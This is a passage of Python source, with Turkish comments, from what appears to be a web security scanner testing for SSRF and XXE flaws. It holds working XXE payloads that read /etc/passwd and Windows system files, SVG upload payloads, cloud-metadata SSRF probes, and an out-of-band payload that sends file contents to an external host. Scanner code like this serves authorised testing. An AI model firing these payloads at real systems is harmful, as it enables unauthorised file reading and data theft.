                        # GÜÇLÜ kanıt: iç-servis banner'ı yanıta yansımış.
                        self.add(bucket, {
                            "type": f"SSRF — Internal Port Open: {ip}:{port}",
                            "severity": "High",
                            "url": url,
                            "parameter": param,
                            "payload": probe_url,
                            "service": service,
                            "evidence": f"Service '{service}' fingerprinted; HTTP 200, "
                                        f"{len(text)} bytes in {elapsed:.2f}s",
                        })
                    elif resp.status_code == 200 and len(text) > 10 and differs:
                        # ZAYIF kanıt: yanıt kapalı-port kontrolünden farklı → olası açık port.
                        self.add(bucket, {
                            "type": f"SSRF — Possible Internal Port Open: {ip}:{port}",
                            "severity": "Medium",
                            "url": url,
                            "parameter": param,
                            "payload": probe_url,
                            "service": service or "Unknown",
                            "evidence": f"Response differs from closed-port control "
                                        f"(status={resp.status_code}, {len(text)} bytes vs "
                                        f"ctrl {ctrl_len} bytes) in {elapsed:.2f}s",
                            "detection_method": "control_differential",
                        })
                    elif differs and elapsed > baseline + threshold:
                        self.add(bucket, {
                            "type": f"SSRF — Blind Internal Port Probe: {ip}:{port}",
                            "severity": "Medium",
                            "url": url,
                            "parameter": param,
                            "payload": probe_url,
                            "evidence": f"Request took {elapsed:.2f}s (baseline {baseline:.2f}s) "
                                        f"and response differs from control",
                            "detection_method": "timing_differential",
                        })
                except (requests.exceptions.RequestException, ValueError) as exc:
                    logger.debug(f"[SSRF] Internal port probe failed for {probe_url!r}: {exc!r}")

    # -------------------------------------------------------------------------
    # Internal service fingerprinting (from ssrf.py SSRFLateralMovementProber)
    # -------------------------------------------------------------------------

    def _test_service_fingerprint(self, url: str, params: List[str], bucket: str):
        """
        Probe known internal service endpoints via SSRF injection.
        Identifies Redis, Elasticsearch, Docker API, MongoDB, Consul, etc.
        """
        if not params:
            return
        param = params[0]

        for service_url in _INTERNAL_SERVICE_TARGETS:
            t_url = _inject_url_param(url, param, service_url)
            try:
                # allow_redirects=False: hedef açık-yönlendirme ise scanner'ın iç
                # servise GERÇEKTEN bağlanmasını engelle (flaky FP + yanlış metodoloji).
                resp = self.session.get(t_url, timeout=5, allow_redirects=False)
                body = (resp.text or "")[:2000]
                if resp.status_code in (200, 401, 403):
                    service = _identify_service(body)
                    if service:
                        self.add(bucket, {
                            "type": "SSRF — Internal Service Fingerprinted",
                            "severity": "High",
                            "url": url,
                            "parameter": param,
                            "payload": service_url,
                            "service": service,
                            "evidence": body[:300],
                        })
                        logger.warning(
                            f"[SSRF] Internal {service} at {service_url} via {url} param={param}"
                        )
            except (requests.exceptions.RequestException, ValueError) as exc:
                logger.debug(f"[SSRF] Service fingerprint failed for {service_url!r}: {exc!r}")

    # -------------------------------------------------------------------------
    # Body-based SSRF
    # -------------------------------------------------------------------------

    def _test_body_ssrf(self, url: str, bucket: str):
        for key in BODY_URL_KEYS:
            for meta_base in METADATA_BASES[:2]:
                for path in AWS_PATHS[:2]:
                    payload = meta_base + path
                    try:
                        resp = self.session.post(url, json={key: payload}, timeout=5)
                        # Reflection muafiyeti: payload echo'su marker'a takılmasın.
                        _clean = (resp.text or "").replace(payload, "")
                        if resp.status_code == 200 and _has_metadata_marker(_clean):
                            self.add(bucket, {
                                "type": "SSRF — Body-Based Cloud Metadata Exposure",
                                "severity": "Critical",
                                "url": url,
                                "parameter": key,
                                "payload": payload,
                                "evidence": resp.text[:300],
                            })
                            return
                    except requests.exceptions.RequestException as exc:
                        logger.debug(f"[SSRF] Body SSRF probe failed for key={key!r}: {exc!r}")

    # -------------------------------------------------------------------------
    # OAST DNS callback
    # -------------------------------------------------------------------------

    def _test_oast_dns(self, url: str, params: List[str], bucket: str):
        domain = self.config.oast.dns_domain
        if not domain:
            return
        token = random_string(8)
        callback_url = f"http://{token}.{domain}/"

        for param in params:
            t_url = _inject_url_param(url, param, callback_url)
            try:
                self.session.get(t_url, timeout=self.config.oast.timeout, allow_redirects=True)
                # Callback GÖNDERMEK doğrulama DEĞİLDİR; yalnız ALINAN OOB çözümleme
                # zafiyettir. Bu yüzden Info + unconfirmed → rapor manşetini sahte
                # High ile şişirmez. Gerçek OOB hit ayrı korelasyon adımında (OAST
                # log poll) High'a yükseltilir.
                self.add(bucket, {
                    "type": "SSRF — OAST DNS Callback Sent (unconfirmed)",
                    "severity": "Info",
                    "unconfirmed": True,
                    "url": url,
                    "parameter": param,
                    "payload": callback_url,
                    "evidence": f"Check DNS logs for {token}.{domain}",
                    "note": "Confirm OOB DNS resolution in your OAST server logs",
                })
                logger.info(f"[SSRF] OAST callback sent for param={param}, token={token}")
            except requests.exceptions.RequestException as exc:
                logger.debug(f"[SSRF] OAST DNS callback failed for param={param!r}: {exc!r}")


# =============================================================================
# XXEScanner
# =============================================================================

class XXEScanner(BaseScanner):
    """
    XML External Entity (XXE) Injection Scanner.

    Techniques:
    - Auto-detect XML-accepting endpoints (/api/xml, /soap, /wsdl, etc.)
    - Classic in-band file read (file:///etc/passwd)
    - CDATA wrapper bypass (combine internal + external DTD entities)
    - Error-based XXE (parameter entity chain forces parse error with file content)
    - Billion Laughs lite (nested entity expansion DoS detection, safe 3-level)
    - External parameter entity double-wrapping file read
    - XXE via SVG upload (image upload endpoints)
    - Blind XXE via OAST DNS callback
    - OOB HTTP data exfiltration via timing detection
    """

    name = "xxe"
    phase = "offensive"

    def __init__(self, session=None, results: Dict = None, debug=False,
                 config: Optional[SSRFXXEConfig] = None):
        super().__init__(session, results, debug)
        self.config = config or SSRFXXEConfig()

    def run(self, url: str, **kwargs) -> Dict:
        bucket = self.name
        self.results.setdefault(bucket, [])

        endpoints = _live_endpoints(kwargs.get("endpoints") or [url], url)
        logger.info(f"[XXE] Scanning {len(endpoints)} endpoints")

        # Her XML hedefi ve her SVG hedefi BİR KEZ (yol bazında) test edilir.
        for ep in _xml_targets_for(endpoints, self.session, 4):
            self._scan_xml_target(ep, bucket)
        svg_seen: Set[str] = set()
        for ep in endpoints:
            k = _path_key(ep)
            if k not in svg_seen:
                svg_seen.add(k)
                self._test_svg_xxe(ep, bucket)
        if self.config.oast.dns_domain:
            for ep in _xml_targets_for(endpoints, self.session, 2):
                self._test_blind_xxe_oast(ep, bucket)
                self._test_oob_http_exfil(ep, bucket)

        return self.results

    def _scan_endpoint(self, url: str, bucket: str):
        """Tek uç için tam XXE testi (geriye dönük uyum; run() tekilleştirilmiş yolu kullanır)."""
        self.run(url, endpoints=[url])

    def _scan_xml_target(self, ep: str, bucket: str) -> None:
        """XML kabul eden tek bir hedefe in-band/hata-tabanlı XXE testleri."""
        # Classic in-band read
        self._test_xml_post(ep, bucket)
        # CDATA bypass
        self._test_cdata_bypass(ep, bucket)
        # Error-based parameter entity
        self._test_error_based_param_entity(ep, bucket)
        # Billion Laughs DoS detection (safe)
        self._test_param_entity_nested(ep, bucket)
        # External parameter entity double-wrap
        self._test_param_entity_external(ep, bucket)

    # -------------------------------------------------------------------------
    # Classic in-band file read
    # -------------------------------------------------------------------------

    def _test_xml_post(self, url: str, bucket: str):
        for target_file in _XXE_TARGETS:
            target_file = substitute_oob(target_file, self.config.oast.dns_domain)
            payload = XXE_POC.replace("{U}", target_file)
            try:
                resp = self.session.post(
                    url, data=payload.encode(),
                    headers={"Content-Type": "application/xml"}, timeout=8,
                )
                text = resp.text or ""
                marker = _detect_xxe_in_response(text)
                if marker:
                    self.add(bucket, {
                        "type": "XXE — Classic In-Band File Read",
                        "severity": "Critical",
                        "url": url,
                        "payload_target": target_file,
                        "evidence": f"Marker '{marker}' found in response: {text[:200]}",
                    })
                    logger.warning(f"[XXE] File read confirmed at {url} via {target_file}")
                    return
                if _xml_parser_error_signal(self.session, url, resp, text):
                    self.add(bucket, {
                        "type": "XXE — DOCTYPE Processing Detected",
                        # Gösterge, kanıt değil: parser DTD'li girdiye hata verdi
                        # (erişilebilir XML parser). Dosya okuma/OOB yok → CVSS
                        # tip eşlemesi (XXE → High) şişirmesin.
                        "severity": "Low",
                        "severity_locked": True,
                        "url": url,
                        "payload_target": target_file,
                        "evidence": ("XML parser error on the DTD payload but not on plain XML — "
                                     "parser is reachable; entity expansion not proven"),
                    })
                    return
            except requests.exceptions.RequestException as exc:
                logger.debug(f"[XXE] XML POST probe failed for {target_file!r}: {exc!r}")

    # -------------------------------------------------------------------------
    # CDATA bypass (ported from xxe.py XXEErrorBasedExtractor._probe_cdata)
    # -------------------------------------------------------------------------

    def _test_cdata_bypass(self, url: str, bucket: str):
        """CDATA wrapper bypass — wraps file content in CDATA to avoid XML parse errors."""
        oob_host = self.config.oast.dns_domain or _OOB_HOST
        _base = _xxe_baseline(self.session, url)
        for fpath in _XXE_TARGET_FILES[:3]:
            xml = (
                '<?xml version="1.0"?>'
                '<!DOCTYPE foo ['
                '  <!ENTITY % start "<![CDATA[">'
                f'  <!ENTITY % content SYSTEM "file://{fpath}">'
                '  <!ENTITY % end "]]>">'
                f'  <!ENTITY % dtd SYSTEM "http://{oob_host}/__cdata.dtd">'
                '  %dtd;'
                ']>'
                '<root><data>&joined;</data></root>'
            )
            resp = _post_xml_payload(self.session, url, xml, timeout=8)
            if resp is None:
                continue
            body = (resp.text or "")[:3000]
            if _xxe_leaks_file(body, _base):
                self.add(bucket, {
                    "type": "XXE — CDATA Bypass File Read",
                    "severity": "Critical",
                    "url": url,
                    "payload_target": fpath,
                    "evidence": body[:300],
                })
                logger.warning(f"[XXE] CDATA bypass confirmed at {url}")
                return

    # -------------------------------------------------------------------------
    # Error-based parameter entity (ported from xxe.py XXEErrorBasedExtractor._probe_error_based)
    # -------------------------------------------------------------------------

    def _test_error_based_param_entity(self, url: str, bucket: str):
        """Parameter entity chaining — parse error forces file content into error message."""
        _base = _xxe_baseline(self.session, url)
        for fpath in _XXE_TARGET_FILES[:3]:
            xml = (
                '<?xml version="1.0"?>'
                '<!DOCTYPE foo ['
                f'  <!ENTITY % file SYSTEM "file://{fpath}">'
                '  <!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM'
                f"  'file:///fake/%file;'>\">"
                '  %eval; %exfil;'
                ']>'
                '<root><id>wstest</id></root>'
            )
            resp = _post_xml_payload(self.session, url, xml, timeout=8)
            if resp is None:
                continue
            body = (resp.text or "")[:3000]
            if _xxe_leaks_file(body, _base):
                self.add(bucket, {
                    "type": "XXE — Error-Based File Leak (Parameter Entity)",
                    "severity": "Critical",
                    "url": url,
                    "payload_target": fpath,
                    "evidence": body[:300],
                })
                logger.warning(f"[XXE] Error-based param entity confirmed at {url}")
                return

    # -------------------------------------------------------------------------
    # Billion Laughs DoS detection (ported from xxe.py XXEParameterEntityProber._probe_nested)
    # -------------------------------------------------------------------------

    def _test_param_entity_nested(self, url: str, bucket: str):
        """Billion Laughs lite — 3 levels, safe (no OOM risk), detects DoS-vulnerable parsers."""
        xml = (
            '<?xml version="1.0"?>'
            '<!DOCTYPE lolz ['
            '  <!ENTITY lol "lol">'
            '  <!ENTITY lol1 "&lol;&lol;&lol;&lol;&lol;">'
            '  <!ENTITY lol2 "&lol1;&lol1;&lol1;">'
            ']>'
            '<root>&lol2;</root>'
        )
        t0 = time.time()
        resp = _post_xml_payload(self.session, url, xml, timeout=10)
        if resp is None:
            return
        elapsed = response_seconds(resp, time.time() - t0)
        text = resp.text or ""
        # Kanıt 1 (kesin): genişlemiş varlık yanıtta — 15 "lol" ardışık yalnız
        # parser &lol2;'yi açınca oluşur (yükün kendisinde bu dizi yok).
        if "lol" * 15 in text:
            self.add(bucket, {
                "type": "XXE — Nested Entity Expansion (DoS Risk)",
                "severity": "High",
                "url": url,
                "evidence": f"Genişlemiş varlık yanıtta: …{text[text.find('lol' * 15):][:80]}…",
            })
            return
        # Kanıt 2 (zaman): sunucu süresi DTD'siz aynı istekten belirgin uzun.
        # Eskiden duvar saati > 5 sn yetiyordu → Tor gecikmesi sahte High.
        if elapsed is None or elapsed <= 5:
            return
        t1 = time.time()
        ctrl = _post_xml_payload(self.session, url, '<?xml version="1.0"?><root>lol</root>', timeout=10)
        ctrl_el = response_seconds(ctrl, time.time() - t1) if ctrl is not None else None
        if ctrl_el is not None and elapsed - ctrl_el > 4:
            self.add(bucket, {
                "type": "XXE — Nested Entity Expansion (DoS Risk)",
                "severity": "Medium",
                "url": url,
                "evidence": (f"Varlıklı istek {elapsed:.2f}s, DTD'siz kontrol {ctrl_el:.2f}s "
                             "(sunucu süresi) — genişleme maliyeti şüphesi"),
            })

    # -------------------------------------------------------------------------
    # External parameter entity double-wrap (ported from xxe.py XXEParameterEntityProber._probe_external_param)
    # -------------------------------------------------------------------------

    def _test_param_entity_external(self, url: str, bucket: str):
        """External parameter entity via double entity wrapping."""
        _base = _xxe_baseline(self.session, url)
        for fpath in _XXE_TARGET_FILES[:3]:
            xml = (
                '<?xml version="1.0"?>'
                '<!DOCTYPE foo ['
                f'  <!ENTITY % remote SYSTEM "file://{fpath}">'
                '  <!ENTITY % wrap "<!ENTITY content \'%remote;\'>">'
                '  %wrap;'
                ']>'
                f'<root><data>&content;</data></root>'
            )
            resp = _post_xml_payload(self.session, url, xml, timeout=8)
            if resp is None:
                continue
            body = (resp.text or "")[:3000]
            if _xxe_leaks_file(body, _base):
                self.add(bucket, {
                    "type": "XXE — External Parameter Entity File Read",
                    "severity": "Critical",
                    "url": url,
                    "payload_target": fpath,
                    "evidence": body[:300],
                })
                logger.warning(f"[XXE] External param entity confirmed at {url}")
                return

    # -------------------------------------------------------------------------
    # XXE via SVG upload
    # -------------------------------------------------------------------------

    def _test_svg_xxe(self, url: str, bucket: str):
        for target_file in _XXE_TARGETS[:2]:
            target_file = substitute_oob(target_file, self.config.oast.dns_domain)
            svg_payload = XXE_SVG.replace("{U}", target_file).encode()
            try:
                resp = self.session.post(
                    url,
                    files={"file": ("ws_xxe.svg", svg_payload, "image/svg+xml")},
                    timeout=8,
                )
                text = resp.text or ""
                marker = _detect_xxe_in_response(text)
                if marker:
                    self.add(bucket, {
                        "type": "XXE — File Read via SVG Upload",
                        "severity": "Critical",
                        "url": url,
                        "payload_target": target_file,
                        "evidence": f"Marker '{marker}' found after SVG upload: {text[:200]}",
                    })
                    logger.warning(f"[XXE] SVG XXE confirmed at {url} reading {target_file}")
                    return
            except requests.exceptions.RequestException as exc:
                logger.debug(f"[XXE] SVG upload probe failed for {target_file!r}: {exc!r}")

    # -------------------------------------------------------------------------
    # Blind XXE via OAST DNS callback
    # -------------------------------------------------------------------------

    def _test_blind_xxe_oast(self, url: str, bucket: str):
        domain = self.config.oast.dns_domain
        if not domain:
            return  # OAST yok → blind OOB doğrulanamaz, anlamsız callback üretme
        token = random_string(8)
        oast_url = f"http://{token}.{domain}/"
        payload = XXE_POC.replace("{U}", oast_url)
        try:
            self.session.post(
                url, data=payload.encode(),
                headers={"Content-Type": "application/xml"},
                timeout=self.config.oast.timeout,
            )
            # Callback GÖNDERMEK ≠ doğrulama. Yalnız ALINAN OOB çözümleme zafiyettir.
            # Info + unconfirmed → her endpoint'te sahte High üretmez (~60x). Gerçek
            # OOB hit OAST poll korelasyonunda High'a yükselir.
            self.add(bucket, {
                "type": "XXE — Blind OOB DNS Callback Sent (unconfirmed)",
                "severity": "Info",
                "unconfirmed": True,
                "url": url,
                "payload_target": oast_url,
                "evidence": f"Check OAST DNS logs for {token}.{domain}",
                "note": "Confirm OOB DNS resolution in your OAST server logs",
            })
        except requests.exceptions.RequestException as exc:
            logger.debug(f"[XXE] Blind OOB DNS probe failed for {url!r}: {exc!r}")

    # -------------------------------------------------------------------------
    # OOB HTTP exfiltration via timing (ported from xxe.py XXEOOBDataExfilChain._probe_http_oob)
    # -------------------------------------------------------------------------

    def _test_oob_http_exfil(self, url: str, bucket: str):
        """HTTP OOB sızdırma yükü — kanıt OAST (interactsh) HTTP etkileşimidir.

        Eskiden "istek > 2.5 sn sürdü" = High bulgu yazılıyordu: Tor/WAF altında
        her istek bunu geçer (sahte High). Süre sunucunun dışarı bağlandığını
        göstermez; geri çağrıyı oast_verification fazı raporlar. Canlı OAST alanı
        yoksa yük gözlenemez → gönderilmez."""
        from websecure.core.payloads import get_active_oob_domain
        oob_host = get_active_oob_domain() or ""
        if not oob_host:
            return
        token = random_string(8)
        for fpath in _XXE_TARGET_FILES[:2]:
            exfil_url = f"http://{oob_host}/xxe?d={token}&f={fpath.replace('/', '_')}"
            xml = (
                '<?xml version="1.0"?>'
                '<!DOCTYPE foo ['
                f'  <!ENTITY % file SYSTEM "file://{fpath}">'
                f'  <!ENTITY % exfil SYSTEM "{exfil_url}&data=%file;">'
                '  %exfil;'
                ']>'
                '<root><data>test</data></root>'
            )
            _post_xml_payload(self.session, url, xml, timeout=10)
        logger.info(f"[XXE] OOB HTTP sızdırma yükleri gönderildi ({url}) — "
                    f"geri çağrı oast_verification fazında raporlanır")


# =============================================================================
# BlindXXEErrorProber — Error-based data exfil via parameter entities
# =============================================================================

class BlindXXEErrorProber(BaseScanner):
    """
    Error-based XXE data exfiltration.

    Sends payloads that force the XML parser to embed file contents into
    parse-error messages (classic error-based XXE). Also probes Windows
    hosts file for universal coverage.

    Techniques:
    - Parameter entity chain forcing /etc/passwd into error path
    - Direct entity reference: <!ENTITY xxe SYSTEM "file://..."><root>&xxe;</root>
    - Windows hosts file detection (127.0.0.1 marker)
    """

    name = "xxe_blind_error"
    phase = "offensive"

    # Linux password file fragments that confirm file-read
    _LINUX_MARKERS = [
        "root:x:0:0", "nobody:x:", "daemon:x:", "bin:x:", "/bin/bash",
        "/bin/sh", "/sbin/nologin",
    ]
    # Windows hosts file marker
    _WIN_MARKER = "127.0.0.1"

    _PAYLOADS = [
        # Error-based parameter entity chain
        (
            '<?xml version="1.0"?>'
            '<!DOCTYPE foo ['
            '  <!ENTITY % xxe SYSTEM "file:///etc/passwd">'
            '  %xxe;'
            ']>'
            '<root>test</root>'
        ),
        # Classic direct entity reference (/etc/passwd)
        (
            '<?xml version="1.0"?>'
            '<!DOCTYPE foo ['
            '  <!ENTITY xxe SYSTEM "file:///etc/passwd">'
            ']>'
            '<root>&xxe;</root>'
        ),
        # Hostname file (Linux)
        (
            '<?xml version="1.0"?>'
            '<!DOCTYPE foo ['
            '  <!ENTITY xxe SYSTEM "file:///etc/hostname">'
            ']>'
            '<root>&xxe;</root>'
        ),
        # Windows hosts file
        (
            '<?xml version="1.0"?>'
            '<!DOCTYPE foo ['
            '  <!ENTITY xxe SYSTEM "file:///C:/Windows/system32/drivers/etc/hosts">'
            ']>'
            '<root>&xxe;</root>'
        ),
    ]

    def __init__(self, session=None, results: Dict = None, debug=False,
                 config: Optional[SSRFXXEConfig] = None):
        super().__init__(session, results, debug)
        self.config = config or SSRFXXEConfig()

    def run(self, url: str, **kwargs) -> Dict:
        bucket = self.name
        self.results.setdefault(bucket, [])
        endpoints = _live_endpoints(kwargs.get("endpoints") or [url], url)
        for xep in _xml_targets_for(endpoints, self.session, 4):
            self._probe(xep, bucket)
        return self.results

    def _probe(self, url: str, bucket: str):
        for xml_payload in self._PAYLOADS:
            resp = _post_xml_payload(self.session, url, xml_payload, timeout=10)
            if resp is None:
                continue
            body = resp.text or ""
            # Linux passwd detection
            for marker in self._LINUX_MARKERS:
                if marker in body:
                    self.add(bucket, {
                        "type": "XXE — Blind Error-Based File Read (Linux)",
                        "severity": "Critical",
                        "url": url,
                        "payload_snippet": xml_payload[:120],
                        "evidence": f"Linux passwd marker '{marker}' found in response: {body[:300]}",
                    })
                    logger.warning(f"[XXE-BlindError] Linux file read confirmed at {url}")
                    return
            # Windows hosts detection
            if self._WIN_MARKER in body and ("localhost" in body.lower() or "::1" in body):
                self.add(bucket, {
                    "type": "XXE — Blind Error-Based File Read (Windows hosts)",
                    "severity": "Critical",
                    "url": url,
                    "payload_snippet": xml_payload[:120],
                    "evidence": f"Windows hosts file marker found in response: {body[:300]}",
                })
                logger.warning(f"[XXE-BlindError] Windows hosts file read confirmed at {url}")
                return


# =============================================================================
# DTDInjectionProber — External DTD parameter entity chaining
# =============================================================================

class DTDInjectionProber(BaseScanner):
    """
    External DTD injection via parameter entity chaining.

    Sends payloads that reference an external DTD server. If ctx has an
    oast_domain it is used as the DTD server; otherwise falls back to the
    AWS metadata endpoint (169.254.169.254) for a combined SSRF/XXE probe.

    Severity:
    - Critical if passwd/metadata markers appear in the response (in-band confirm)
    - High    if DTD reference was accepted (OOB not confirmed)
    """

    name = "xxe_dtd"
    phase = "offensive"

    _CHAIN_TEMPLATE = (
        '<?xml version="1.0"?>'
        '<!DOCTYPE foo ['
        '  <!ENTITY % dtd SYSTEM "{DTD_URL}">'
        '  %dtd;'
        '  %file;'
        '  %eval;'
        '  %error;'
        ']>'
        '<root>test</root>'
    )
    _SIMPLE_TEMPLATE = (
        '<?xml version="1.0"?>'
        '<!DOCTYPE foo ['
        '  <!ENTITY % dtd SYSTEM "{DTD_URL}">'
        '  %dtd;'
        ']>'
        '<root>test</root>'
    )

    # XXE dosya-okuma KANITI yalnız gerçek dosya içeriği olabilir. "127.0.0.1",
    # "ami-id", "instance-id" KALDIRILDI: bunlar son derece yaygın string'ler
    # (örn. ana sayfadaki '/ping?host=127.0.0.1' linki) ve XML POST'un yanıtında
    # geçince her endpoint'te sahte "In-Band Confirmed Critical" üretiyordu (~42x).
    _CONFIRM_MARKERS = [
        "root:x:0:0", "nobody:x:", "daemon:x:", "/bin/bash",
    ]

    def __init__(self, session=None, results: Dict = None, debug=False,
                 config: Optional[SSRFXXEConfig] = None):
        super().__init__(session, results, debug)
        self.config = config or SSRFXXEConfig()

    def run(self, url: str, **kwargs) -> Dict:
        bucket = self.name
        self.results.setdefault(bucket, [])
        # Determine DTD server
        oast_domain = self.config.oast.dns_domain
        if oast_domain:
            dtd_urls = [
                f"http://{oast_domain}/evil.dtd",
                f"http://{oast_domain}/wrapper.dtd",
            ]
        else:
            # SSRF double-hit: cloud metadata as DTD server
            dtd_urls = [
                "http://169.254.169.254/evil.dtd",
                "http://169.254.169.254/latest/meta-data/",
            ]

        endpoints: List[str] = kwargs.get("endpoints") or [url]
        for xep in _xml_targets_for(endpoints, self.session, 3):
            for dtd_url in dtd_urls:
                self._probe(xep, dtd_url, bucket)
        return self.results

    def _probe(self, url: str, dtd_url: str, bucket: str):
        for template in (self._CHAIN_TEMPLATE, self._SIMPLE_TEMPLATE):
            payload = template.replace("{DTD_URL}", dtd_url)
            resp = _post_xml_payload(self.session, url, payload, timeout=10)
            if resp is None:
                continue
            body = resp.text or ""

            # Check for in-band confirmation
            for marker in self._CONFIRM_MARKERS:
                if marker in body:
                    self.add(bucket, {
                        "type": "XXE — External DTD Injection (In-Band Confirmed)",
                        "severity": "Critical",
                        "url": url,
                        "dtd_url": dtd_url,
                        "evidence": f"Marker '{marker}' in response: {body[:300]}",
                    })
                    logger.warning(f"[XXE-DTD] DTD injection confirmed at {url} via {dtd_url}")
                    return

            # Accepted but unconfirmed (no rejection error). OAST yapılandırılmamışsa
            # bu bulgu ASLA doğrulanamaz (OOB log yok) → emit etme; aksi halde her
            # endpoint için anlamsız Info gürültüsü üretir.
            if resp.status_code in (200, 400, 500) and self.config.oast.dns_domain:
                no_reject = not re.search(
                    r"DOCTYPE.*not.*allowed|entity.*not.*permitted|external.*entity.*disabled",
                    body, re.I
                )
                if no_reject and resp.status_code == 200:
                    # Düz 200 + "reddetmedi" XXE KANITI DEĞİL: XML işlemeyen sunucu da
                    # XML POST'a 200 döner (ana sayfa/echo). "OOB Unconfirmed" zaten
                    # doğrulanmamış → Info + unconfirmed (eskiden High → her endpoint'te
                    # sahte bulgu ~19x). Gerçek OOB hit korelasyonda yükseltilir.
                    self.add(bucket, {
                        "type": "XXE — External DTD Reference Accepted (OOB Unconfirmed)",
                        "severity": "Info",
                        "unconfirmed": True,
                        "url": url,
                        "dtd_url": dtd_url,
                        "evidence": (
                            f"Server responded {resp.status_code} without rejection — "
                            f"verify OOB in OAST/listener logs for {dtd_url}"
                        ),
                        "note": "Confirm OOB DTD fetch in your OAST server logs",
                    })
                    logger.info(f"[XXE-DTD] DTD reference accepted at {url}, OOB unconfirmed")
                    return


# =============================================================================
# SVGXXEProber — XXE via SVG multipart file upload
# =============================================================================

class SVGXXEProber(BaseScanner):
    """
    XXE injection via SVG file upload endpoints.

    Crafts a malicious SVG containing external entity references and uploads
    it as a multipart form file. Probes common upload endpoints automatically.

    Severity: Critical if passwd/hostname markers appear in the response.
    """

    name = "xxe_svg"
    phase = "offensive"

    _SVG_TEMPLATE = (
        '<?xml version="1.0"?>'
        '<!DOCTYPE foo ['
        '  <!ENTITY xxe SYSTEM "{FILE_URI}">'
        ']>'
        '<svg xmlns="http://www.w3.org/2000/svg">'
        '  <text>&xxe;</text>'
        '</svg>'
    )

    _TARGET_FILES = [
        "file:///etc/passwd",
        "file:///etc/hostname",
        "file:///etc/hosts",
        "file:///windows/win.ini",
        "file:///C:/Windows/win.ini",
    ]

    _UPLOAD_PATHS = [
        "/upload", "/api/upload", "/avatar", "/profile/picture",
        "/api/v1/upload", "/api/avatar", "/media/upload", "/image/upload",
    ]

    _CONFIRM_MARKERS = [
        "root:x:0:0", "nobody:x:", "daemon:x:", "/bin/bash",
        "[fonts]", "for 16-bit",  # "127.0.0.1" KALDIRILDI (çok yaygın → sahte XXE)
    ]

    def __init__(self, session=None, results: Dict = None, debug=False,
                 config: Optional[SSRFXXEConfig] = None):
        super().__init__(session, results, debug)
        self.config = config or SSRFXXEConfig()

    def run(self, url: str, **kwargs) -> Dict:
        bucket = self.name
        self.results.setdefault(bucket, [])
        endpoints: List[str] = kwargs.get("endpoints") or [url]
        # Uç noktanın kendisi + orijinin ortak yükleme yolları; orijin yolları
        # her uç için tekrar denenmesin diye yol bazında tekilleştirilir.
        seen: Set[str] = set()
        for ep in endpoints:
            parsed = urlparse(ep)
            base = f"{parsed.scheme}://{parsed.netloc}"
            upload_targets = [ep] + [urljoin(base + "/", path.lstrip("/"))
                                     for path in self._UPLOAD_PATHS]
            for target in upload_targets:
                k = _path_key(target)
                if k in seen:
                    continue
                seen.add(k)
                self._probe(target, bucket)
        return self.results

    def _probe(self, url: str, bucket: str):
        for file_uri in self._TARGET_FILES:
            svg_body = self._SVG_TEMPLATE.replace("{FILE_URI}", file_uri).encode("utf-8")
            try:
                resp = self.session.post(
                    url,
                    files={"file": ("evil.svg", svg_body, "image/svg+xml")},
                    timeout=10,
                )
                body = resp.text or ""
                for marker in self._CONFIRM_MARKERS:
                    if marker in body:
                        self.add(bucket, {
                            "type": "XXE — SVG Upload File Read",
                            "severity": "Critical",
                            "url": url,
                            "payload_file": file_uri,
                            "evidence": f"Marker '{marker}' found after SVG upload: {body[:300]}",
                        })
                        logger.warning(
                            f"[XXE-SVG] SVG upload file read confirmed at {url} "
                            f"reading {file_uri}"
                        )
                        return
            except requests.exceptions.RequestException as exc:
                logger.debug(f"[XXE-SVG] Upload probe failed for {url} ({file_uri}): {exc!r}")


# =============================================================================
# XXECDATABypassProber — CDATA bypass and XInclude probe
# =============================================================================

class XXECDATABypassProber(BaseScanner):
    """
    CDATA bypass and XInclude XXE probe.

    CDATA bypass wraps file content in CDATA sections to avoid XML parse
    errors caused by special characters in file content. XInclude uses a
    completely different XML feature (xi:include) to achieve file read
    without DOCTYPE at all.

    Severity: Critical if passwd/hostname markers appear in the response.
    """

    name = "xxe_cdata"
    phase = "offensive"

    _CDATA_TEMPLATE = (
        '<?xml version="1.0"?>'
        '<!DOCTYPE foo ['
        '  <!ENTITY % start "<![CDATA[">'
        '  <!ENTITY % file SYSTEM "file://{FILE_PATH}">'
        '  <!ENTITY % end "]]>">'
        '  <!ENTITY % dtd SYSTEM "http://{OOB_HOST}/__cdata_wrapper.dtd">'
        '  %dtd;'
        ']>'
        '<root><data>&joined;</data></root>'
    )

    _XINCLUDE_TEMPLATE = (
        '<?xml version="1.0"?>'
        '<root xmlns:xi="http://www.w3.org/2001/XInclude">'
        '  <xi:include parse="text" href="file://{FILE_PATH}"/>'
        '</root>'
    )

    _NAMESPACE_CONFUSION_TEMPLATE = (
        '<?xml version="1.0"?>'
        '<data xmlns:xi="http://www.w3.org/2001/XInclude">'
        '  <xi:include href="file://{FILE_PATH}" parse="text"/>'
        '</data>'
    )

    _TARGET_FILES = [
        "etc/passwd", "etc/hostname", "etc/hosts",
        "windows/win.ini", "C:/Windows/win.ini",
    ]

    _CONFIRM_MARKERS = [
        "root:x:0:0", "nobody:x:", "daemon:x:", "/bin/bash",
        "[fonts]", "for 16-bit",  # "127.0.0.1" KALDIRILDI (çok yaygın → sahte XXE)
    ]

    def __init__(self, session=None, results: Dict = None, debug=False,
                 config: Optional[SSRFXXEConfig] = None):
        super().__init__(session, results, debug)
        self.config = config or SSRFXXEConfig()

    def run(self, url: str, **kwargs) -> Dict:
        bucket = self.name
        self.results.setdefault(bucket, [])
        oob_host = self.config.oast.dns_domain or _OOB_HOST
        endpoints: List[str] = kwargs.get("endpoints") or [url]
        for xep in _xml_targets_for(endpoints, self.session, 4):
            self._probe_cdata(xep, oob_host, bucket)
            self._probe_xinclude(xep, bucket)
        return self.results

    def _probe_cdata(self, url: str, oob_host: str, bucket: str):
        for fpath in self._TARGET_FILES:
            payload = (
                self._CDATA_TEMPLATE
                .replace("{FILE_PATH}", fpath)
                .replace("{OOB_HOST}", oob_host)
            )
            resp = _post_xml_payload(self.session, url, payload, timeout=10)
            if resp is None:
                continue
            body = resp.text or ""
            for marker in self._CONFIRM_MARKERS:
                if marker in body:
                    self.add(bucket, {
                        "type": "XXE — CDATA Bypass File Read",
                        "severity": "Critical",
                        "url": url,
                        "payload_file": fpath,
                        "evidence": f"CDATA bypass marker '{marker}' in response: {body[:300]}",
                    })
                    logger.warning(f"[XXE-CDATA] CDATA bypass confirmed at {url} reading {fpath}")
                    return

    def _probe_xinclude(self, url: str, bucket: str):
        for fpath in self._TARGET_FILES:
